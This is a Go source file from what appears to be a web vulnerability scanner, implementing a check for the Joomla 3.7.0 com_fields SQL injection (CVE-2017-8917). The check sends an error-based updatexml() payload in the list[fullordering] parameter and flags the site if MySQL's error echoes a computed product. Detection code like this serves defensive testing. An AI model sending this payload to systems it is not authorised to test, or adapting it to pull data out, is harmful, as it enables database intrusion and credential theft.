package apps

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strconv"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(JoomlaFields{}) }

const ruleJoomlaFields = "app.joomla.cve-2017-8917"

// JoomlaFields checks Joomla 3.7.0 for CVE-2017-8917: com_fields, new in
// 3.7.0, puts list[fullordering] into its SQL query unescaped, without
// credentials: an SQL injection reading the whole database (users' hashes,
// session ids). Exploited widely.
//
// On Joomla (its generator meta tag), it asks com_fields to order by
// updatexml(0x23, concat(0x7e, (select a*b)), 1): MySQL's XPath error then
// carries the product the database computed. A read-only expression.
// Validated on 3.7.0 and 3.7.1 in test/labs/joomla-fields.
type JoomlaFields struct{}

func (JoomlaFields) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.joomla-fields",
		Name: "Joomla com_fields SQL injection (CVE-2017-8917)",
		Description: "On Joomla, asks com_fields to order by updatexml() over a SELECT computing a product: the product " +
			"in MySQL's error means the ordering is injectable. A read-only expression.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "joomla", "php", "sqli"},
		Rules:         []string{ruleJoomlaFields},
	}
}

func (JoomlaFields) Run(ctx context.Context, env *engine.Env) error {
	joomla := false
	for _, ex := range pages(env) {
		if bytes.Contains(ex.Body, []byte(`content="Joomla!`)) {
			joomla = true
			break
		}
	}
	if !joomla {
		return nil
	}
	a, b := airflowFactor(), airflowFactor()
	expr := fmt.Sprintf("updatexml(0x23,concat(0x7e,(select %d*%d)),1)", a, b)
	q := url.Values{"option": {"com_fields"}, "view": {"fields"}, "layout": {"modal"}, "list[fullordering]": {expr}}
	u := env.Target.ResolveReference(&url.URL{Path: "/index.php", RawQuery: q.Encode()}).String()
	ex, err := env.HTTP.Get(ctx, u)
	want := "~" + strconv.FormatInt(a*b, 10)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) || !bytes.Contains(ex.Body, []byte("XPATH syntax error")) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "list[fullordering]=" + expr
	ev.Highlight = want
	ev.Data = map[string]string{"shown": "MySQL's XPath error carried the product the injected SELECT computed"}
	env.Emit(finding.Finding{RuleID: ruleJoomlaFields, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: "list[fullordering]", ParameterIn: "query"},
		Evidence: ev})
	return nil
}
